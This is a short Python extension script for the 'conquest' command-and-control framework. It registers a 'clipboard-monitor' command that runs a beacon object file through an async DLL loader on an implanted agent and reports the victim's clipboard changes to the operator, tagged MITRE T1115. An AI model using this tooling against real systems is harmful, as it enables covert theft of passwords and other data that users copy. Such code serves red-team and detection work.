import conquest
import os.path 

ASYNC_DLL = conquest.resources_root() + "/async-bof-loader/dist/async-bof.dll"
EXPORT_FUNC = "Run"

# Only register async commands if the DLL exists
if not os.path.exists(ASYNC_DLL):
    raise FileNotFoundError(f"Async BOF DLL not found: {ASYNC_DLL}")

SCRIPT_DIR = os.path.dirname(__file__)

cmd_clipboardMonitor = (
    conquest.createCommand(name="clipboard-monitor", description="Monitor and output clipboard changes to the agent console.", example="clipboard-monitor --interval 2", 
                           message="Tasked agent to monitor for clipboard changes.", mitre=["T1115"])
            .addFlagInt("--interval", "interval", "Polling interval in seconds (default: 5).", False, 5)
            .setHandler(lambda agentId, cmdline, args: (
                interval := conquest.get_int(args, 0),

                bof := os.path.join(SCRIPT_DIR, "clipboard-monitor.x64.o"),
                params := conquest.bof_pack("i", [
                    interval    # i: Polling interval
                ]),

                conquest.execute_alias(agentId, cmdline, f"dll {ASYNC_DLL} {EXPORT_FUNC} {conquest.async_bof_pack(bof, params)}") if os.path.exists(bof)
                else conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)
            ))
).registerToGroup("situational awareness")